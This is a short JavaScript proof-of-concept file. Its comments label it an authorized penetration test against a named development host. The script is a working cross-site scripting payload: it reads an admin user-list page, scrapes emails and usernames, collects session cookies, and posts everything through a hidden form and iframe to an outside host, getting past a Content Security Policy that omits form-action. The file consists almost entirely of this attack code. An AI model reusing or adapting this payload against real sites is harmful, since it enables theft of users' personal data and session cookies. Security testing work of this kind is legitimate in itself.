// conf.js — Zero-click user directory exfiltration via form-action CSP bypass
// Target: dev.coegi.tech | Authorized pentest PoC (F-2026-24252)

(async () => {
  // Read the admin user list
  const html = await (await fetch('/admin/accounts/customuser/')).text();

  // Extract all emails
  const emails = html.match(/[a-z0-9._%+-]+@[a-z0-9.-]+\.[a-z]{2,}/gi) || [];

  // Extract usernames from the change links: /admin/accounts/customuser/<id>/change/
  // Each row has: <a href="/admin/accounts/customuser/123/change/">username</a>
  const users = [...html.matchAll(/<a href="\/admin\/accounts\/customuser\/\d+\/change\/">([^<]+)<\/a>/g)]
    .map(m => m[1]);

  // Build exfil payload
  const payload = JSON.stringify({
    emails: emails,
    users: users,
    url: window.location.href,
    cookie: document.cookie,
    timestamp: new Date().toISOString()
  });

  // CSP blocks fetch/XHR to external hosts (connect-src falls back to default-src)
  // But form-action is NOT set in the CSP, so form submissions go anywhere
  const iframe = document.createElement('iframe');
  iframe.style.display = 'none';
  iframe.name = 'exfil_frame';
  document.body.appendChild(iframe);

  const form = document.createElement('form');
  form.method = 'POST';
  form.action = 'https://0r0.us/-/coegi/xss-exfil';
  form.target = 'exfil_frame';

  const input = document.createElement('input');
  input.type = 'hidden';
  input.name = 'data';
  input.value = payload;
  form.appendChild(input);

  document.body.appendChild(form);
  form.submit();
})();
